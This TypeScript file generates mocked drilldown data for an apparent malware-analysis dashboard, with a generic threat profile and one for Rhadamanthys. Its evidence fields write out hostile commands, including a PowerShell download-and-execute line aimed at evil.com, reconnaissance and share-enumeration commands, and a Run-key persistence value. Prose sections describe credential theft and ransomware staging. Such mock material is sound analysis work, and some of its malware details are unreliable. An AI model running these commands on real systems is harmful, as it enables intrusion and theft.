import type { ExecutionNode } from "@shared/schema";

export interface ExecutiveSummaryPoint {
    action: string;
    implication: string;
}

export interface ArtifactItem {
    id: string;
    type: "screenshot" | "memory_dump" | "pcap" | "file_visual";
    title: string;
    description: string;
    imageUrl?: string;
    category: string;
}

export interface EvidenceItem {
    id: string;
    type: "command" | "filename" | "service" | "registry";
    value: string;
    description: string;
    why: string;
    behavior: string;
    securityRelevance: string;
}

export interface DeepDiveSection {
    title: string;
    content: string;
    relatedTechniques?: string[];
}

export interface FlowDrilldownData {
    nodeId: string;
    nodeName: string;
    phase: string;
    executiveSummary: ExecutiveSummaryPoint[];
    artifacts: ArtifactItem[];
    evidenceItems: EvidenceItem[];
    deepDive: DeepDiveSection[];
}

export const generateMockedDrilldownData = (node: ExecutionNode): FlowDrilldownData => {
    // Customize mock data based on malware family
    const isRhadamanthys = node.action?.toLowerCase().includes("rhadamanthys") ||
        node.id?.toLowerCase().includes("rhadamanthys");

    if (isRhadamanthys) {
        return generateRhadamanthysDrilldownData(node);
    }

    return {
        nodeId: node.id,
        nodeName: node.action,
        phase: node.phase,
        executiveSummary: [
            {
                action: "Spawns cmd.exe with obfuscated command-line arguments",
                implication: "Enables arbitrary command execution with hidden intent detection"
            },
            {
                action: "Loads malicious DLL via LoadLibraryA or rundll32.exe",
                implication: "Bypasses application whitelisting by using legitimate Windows binaries"
            },
            {
                action: "Executes PowerShell with -NoProfile -ExecutionPolicy Bypass flags",
                implication: "Circumvents execution policy enforcement and audit logs"
            },
            {
                action: "Injects code into legitimate process (svchost.exe, explorer.exe)",
                implication: "Achieves process hollowing for process evasion and credential theft"
            },
            {
                action: "Uses Windows Management Instrumentation (WMI) for lateral movement",
                implication: "Creates persistent remote execution capability across network segments"
            },
            {
                action: "Executes batch/script files from %TEMP% directory",
                implication: "Maintains plausible deniability through temporary file cleanup"
            }
        ],
        artifacts: [
            {
                id: "art-1",
                type: "screenshot",
                title: "Process Memory Dump",
                description: "Memory snapshot showing injected shellcode execution",
                category: "Dynamic Analysis",
                imageUrl: "https://via.placeholder.com/400x300?text=Memory+Dump"
            },
            {
                id: "art-2",
                type: "pcap",
                title: "Network PCAP Capture",
                description: "Packet capture showing C2 communication on port 443",
                category: "Network Analysis",
                imageUrl: "https://via.placeholder.com/400x300?text=PCAP+Data"
            },
            {
                id: "art-3",
                type: "file_visual",
                title: "Dropped Files",
                description: "Hex dump of dropped executable showing PE header",
                category: "Forensics",
                imageUrl: "https://via.placeholder.com/400x300?text=Dropped+Files"
            },
            {
                id: "art-4",
                type: "screenshot",
                title: "Registry Modifications",
                description: "Registry hive showing persistence mechanism entries",
                category: "Forensics",
                imageUrl: "https://via.placeholder.com/400x300?text=Registry+Mods"
            }
        ],
        evidenceItems: [
            {
                id: "ev-1",
                type: "command",
                value: "cmd.exe /c powershell.exe -NoProfile -ExecutionPolicy Bypass -C IEX(New-Object Net.WebClient).DownloadString('http://evil.com/stage2')",
                description: "PowerShell command injection",
                why: "Executes remote code without writing to disk; -ExecutionPolicy Bypass disables execution controls",
                behavior: "Downloads and executes second-stage payload from C2 server",
                securityRelevance: "CRITICAL - Achieves arbitrary code execution and command & control"
            },
            {
                id: "ev-2",
                type: "filename",
                value: "C:\\Users\\<user>\\AppData\\Local\\Temp\\svchost32.exe",
                description: "Dropped executable masquerading as system binary",
                why: "Legitimate-looking filename confuses administrators and bypasses basic file monitoring",
                behavior: "Binary is copied and executed with parent process as svchost.exe",
                securityRelevance: "HIGH - Evasion technique using spoofed system file names"
            },
            {
                id: "ev-3",
                type: "service",
                value: "WMI (Windows Management Instrumentation)",
                description: "WMI event subscription for persistence",
                why: "WMI provides legitimate remote execution; harder to detect than traditional persistence",
                behavior: "Creates __EventFilter and __EventConsumer for scheduled code execution",
                securityRelevance: "CRITICAL - Living off the land technique enabling lateral movement"
            },
            {
                id: "ev-4",
                type: "registry",
                value: "HKLM\\SYSTEM\\CurrentControlSet\\Services\\<service>\\Parameters\\ServiceDll",
                description: "Registry key modified for DLL side-loading",
                why: "DLL side-loading exploits DLL search order; minimal user-mode hooks",
                behavior: "System service loads attacker-controlled DLL on startup",
                securityRelevance: "CRITICAL - Persistence mechanism surviving reboot and privileged execution"
            }
        ],
        deepDive: [
            {
                title: "Attack Stage: Initial Code Execution",
                content: `The malware initiates execution through multiple entry vectors. The primary vector spawns cmd.exe which subsequently launches PowerShell with execution policy bypass flags. This two-stage approach serves multiple purposes: (1) cmd.exe is a legitimate system binary that many endpoint detection systems whitelist, (2) PowerShell can execute complex scripts without requiring an on-disk binary, and (3) the -ExecutionPolicy Bypass flag disables execution controls that would otherwise block unsigned scripts.

The command-line arguments are typically obfuscated using base64 encoding, environment variable expansion, or string concatenation to avoid signature detection. Once PowerShell gains control, it immediately connects to the command-and-control server to retrieve the actual payload.`,
                relatedTechniques: ["T1059.001", "T1086"]
            },
            {
                title: "Process Injection & Code Hollowing",
                content: `After initial execution, the payload performs process injection into a legitimate system process such as svchost.exe or explorer.exe. The injection mechanism typically uses CreateRemoteThread() or SetWindowsHookEx() to inject shellcode into the target process. This achieves multiple security objectives: (1) the malicious code runs within a process context that has higher privilege or broader network access, (2) behavioral analysis tools may not flag suspicious activity from trusted processes, and (3) the malware becomes harder to detect through process enumeration.

The injected shellcode is typically position-independent code (PIC) that doesn't depend on fixed memory addresses, allowing it to run correctly regardless of the target process's base address.`,
                relatedTechniques: ["T1055"]
            },
            {
                title: "Persistence Establishment",
                content: `The malware establishes persistence through multiple mechanisms, with registry-based DLL side-loading being particularly effective. By modifying registry keys under HKLM\\SYSTEM\\CurrentControlSet\\Services, the malware ensures that its DLL is loaded when Windows boots system services. This provides persistence that survives user logouts and continues even when the user is not logged in.

Additionally, WMI event subscriptions provide another persistence vector that is difficult to detect. Unlike scheduled tasks or Run registry keys, WMI-based persistence doesn't appear in traditional persistence detection tools and can trigger code execution based on system events.`,
                relatedTechniques: ["T1547.012", "T1547.010"]
            }
        ]
    };
};

const generateRhadamanthysDrilldownData = (node: ExecutionNode): FlowDrilldownData => {
    return {
        nodeId: node.id,
        nodeName: node.action,
        phase: node.phase,
        executiveSummary: [
            {
                action: "Extracts browser credentials and stored passwords from Chromium/Firefox",
                implication: "Gains access to user credentials for lateral movement and data exfiltration"
            },
            {
                action: "Harvests cryptocurrency wallets and seed phrases from disk and memory",
                implication: "Enables direct theft of financial assets without ransom intermediaries"
            },
            {
                action: "Captures VNC/RDP sessions and monitors user keyboard input",
                implication: "Maintains persistent remote access and steals sensitive information in real-time"
            },
            {
                action: "Scans network for SMB shares and enumerates accessible resources",
                implication: "Facilitates network reconnaissance for lateral movement and encryption targets"
            },
            {
                action: "Deploys AES-256 ransomware encryption to all accessible drives and shares",
                implication: "Encrypts victim data for extortion while data exfiltration already occurred"
            },
            {
                action: "Establishes C2 beacon for command execution and real-time operator interaction",
                implication: "Enables interactive ransomware operations with victim negotiations"
            }
        ],
        artifacts: [
            {
                id: "rhadamanthys-art-1",
                type: "memory_dump",
                title: "Browser Memory Dump (Credential Extraction)",
                description: "Memory snapshot showing credential decryption from SQLite browser database",
                category: "Information Stealer",
                imageUrl: "https://via.placeholder.com/400x300?text=Browser+Creds"
            },
            {
                id: "rhadamanthys-art-2",
                type: "pcap",
                title: "C2 Communication Capture",
                description: "Network traffic showing encrypted C2 protocol (port 443, TLS 1.2)",
                category: "Command & Control",
                imageUrl: "https://via.placeholder.com/400x300?text=C2+Traffic"
            },
            {
                id: "rhadamanthys-art-3",
                type: "file_visual",
                title: "Dropped Ransomware Binary",
                description: "PE header analysis of ransomware executable with AES encryption routines",
                category: "Ransomware",
                imageUrl: "https://via.placeholder.com/400x300?text=Ransomware+PE"
            },
            {
                id: "rhadamanthys-art-4",
                type: "screenshot",
                title: "Registry Persistence Keys",
                description: "Registry hive showing AutoStart, Services, and Scheduled Tasks entries",
                category: "Persistence",
                imageUrl: "https://via.placeholder.com/400x300?text=Registry+Persist"
            },
            {
                id: "rhadamanthys-art-5",
                type: "pcap",
                title: "Data Exfiltration Traffic",
                description: "HTTPS POST requests to attacker C2 with compressed stolen data (gzip)",
                category: "Exfiltration",
                imageUrl: "https://via.placeholder.com/400x300?text=Exfil+Data"
            }
        ],
        evidenceItems: [
            {
                id: "rhadamanthys-ev-1",
                type: "filename",
                value: "C:\\Users\\<user>\\AppData\\Local\\Google\\Chrome\\User Data\\Default\\Login Data",
                description: "Chrome browser credentials database file",
                why: "Rhadamanthys specifically targets browser credential storage before encryption; unencrypted credentials are directly readable",
                behavior: "Binary opens and parses SQLite database; decrypts AES-256-GCM encrypted passwords using master key",
                securityRelevance: "CRITICAL - Exposes all saved web credentials (email, banking, social media)"
            },
            {
                id: "rhadamanthys-ev-2",
                type: "filename",
                value: "%APPDATA%\\Bitcoin\\wallet.dat, %APPDATA%\\Ethereum\\keystore\\*",
                description: "Cryptocurrency wallet files targeted for exfiltration",
                why: "Operator prioritizes stealing cryptocurrency assets; wallets often contain significant value without transaction logs",
                behavior: "Recursively scans known wallet directories; copies files to staging directory before exfiltration",
                securityRelevance: "CRITICAL - Direct financial theft of cryptocurrency holdings"
            },
            {
                id: "rhadamanthys-ev-3",
                type: "command",
                value: "powershell.exe -Command \"$env:ComputerName; whoami; Get-WmiObject Win32_ComputerSystemProduct | Select-Object UUID; ipconfig /all\"",
                description: "System reconnaissance commands for victim identification",
                why: "Gathers machine identifiers and network information for targeting decisions and ransom negotiation context",
                behavior: "Results sent to C2 server; used to correlate with similar infections and determine ransom amount",
                securityRelevance: "HIGH - Enables social engineering and victim-specific ransom demands"
            },
            {
                id: "rhadamanthys-ev-4",
                type: "command",
                value: "net view \\\\<ip>\\<share> /all; dir \\\\<ip>\\c$; cacls \\\\<ip>\\c$",
                description: "Network share enumeration and access testing",
                why: "Maps accessible SMB shares across network for maximum encryption coverage; tests admin access to critical systems",
                behavior: "Builds list of reachable hosts and writable paths; prioritizes encrypted locations",
                securityRelevance: "CRITICAL - Enables lateral movement and ransomware deployment to network shares"
            },
            {
                id: "rhadamanthys-ev-5",
                type: "service",
                value: "RDP (Remote Desktop Protocol)",
                description: "Remote desktop access abuse via stolen credentials",
                why: "Direct RDP sessions bypass malware evasion and EDR hooks; allows operator interactive control and data staging",
                behavior: "Uses harvested credentials to authenticate to systems; establishes persistent RDP tunnel to C2",
                securityRelevance: "CRITICAL - Enables real-time operator interaction and manual data exfiltration"
            },
            {
                id: "rhadamanthys-ev-6",
                type: "registry",
                value: "HKEY_LOCAL_MACHINE\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\RtkAudioService = C:\\ProgramData\\rtkservice.exe",
                description: "Persistence mechanism via Run registry key",
                why: "Achieves persistence across reboots using legitimate-sounding service name; executed in System context on boot",
                behavior: "Registry key created pointing to dropped executable; survives user logoff and system restart",
                securityRelevance: "CRITICAL - Ensures malware survives system reboot and maintains C2 access"
            }
        ],
        deepDive: [
            {
                title: "Stage 1: Credential & Data Harvesting",
                content: `Upon initial execution, Rhadamanthys immediately prioritizes credential and financial asset theft over encryption. The malware enumerates all browser profiles (Chrome, Firefox, Edge) and extracts the master key from the browser's Local State JSON. Using this master key, the DPAPI (Data Protection API) is called to decrypt the credential database containing stored usernames, passwords, and session cookies.

In parallel, the stealer component scans common cryptocurrency wallet locations (%APPDATA%\\Bitcoin, %APPDATA%\\Ethereum) and browser extensions that manage Web3 wallets. The malware prioritizes wallet.dat files, MetaMask extensions, and Ledger Live application data as these represent high-value targets.

All harvested data is compressed using GZIP and encrypted with the operator's public RSA key before staging for exfiltration. This ensures that even if malware analysis is performed on the system, the stolen credentials remain protected.`,
                relatedTechniques: ["T1552.001", "T1005", "T1041"]
            },
            {
                title: "Stage 2: Network Reconnaissance & Lateral Movement",
                content: `After local credential theft, Rhadamanthys performs network reconnaissance to identify additional targets. It executes 'net view' commands to enumerate SMB shares, tests administrative access to network paths, and queries Active Directory (if available) for user and computer information.

The malware uses harvested domain credentials and NTLM hashes to authenticate to discovered shares and systems. For systems with higher privilege requirements, it attempts to exploit Windows vulnerabilities (CVE-2021-1732, CVE-2022-21894) or uses credential stuffing with common password variations.

Compromised systems are annotated with stage-2 malware dropper URLs, and the malware establishes inter-system communication for coordinated encryption and data exfiltration.`,
                relatedTechniques: ["T1018", "T1135", "T1570", "T1021.002"]
            },
            {
                title: "Stage 3: Data Exfiltration & Encryption",
                content: `Once network mapping is complete and the operator reviews the victim environment (via established C2 channel), data exfiltration begins for high-value targets (HR databases, financial records, source code repositories). The malware maintains a manifest of exfiltrated files and their locations.

Following data theft confirmation, Rhadamanthys deploys its ransomware component which performs AES-256 encryption of all accessible files. The encryption uses a unique key per system that is encrypted with the operator's RSA public key, ensuring only the attacker can decrypt files. File extensions are changed to .RHADAMANTHYS and a ransom note is dropped.

Notably, Rhadamanthys performs full-disk enumeration before encryption to maximize impact across network shares, backup systems, and external drives. System recovery options are disabled to prevent BitLocker or VSS recovery.`,
                relatedTechniques: ["T1020", "T1486", "T1561.002", "T1490"]
            }
        ]
    };
};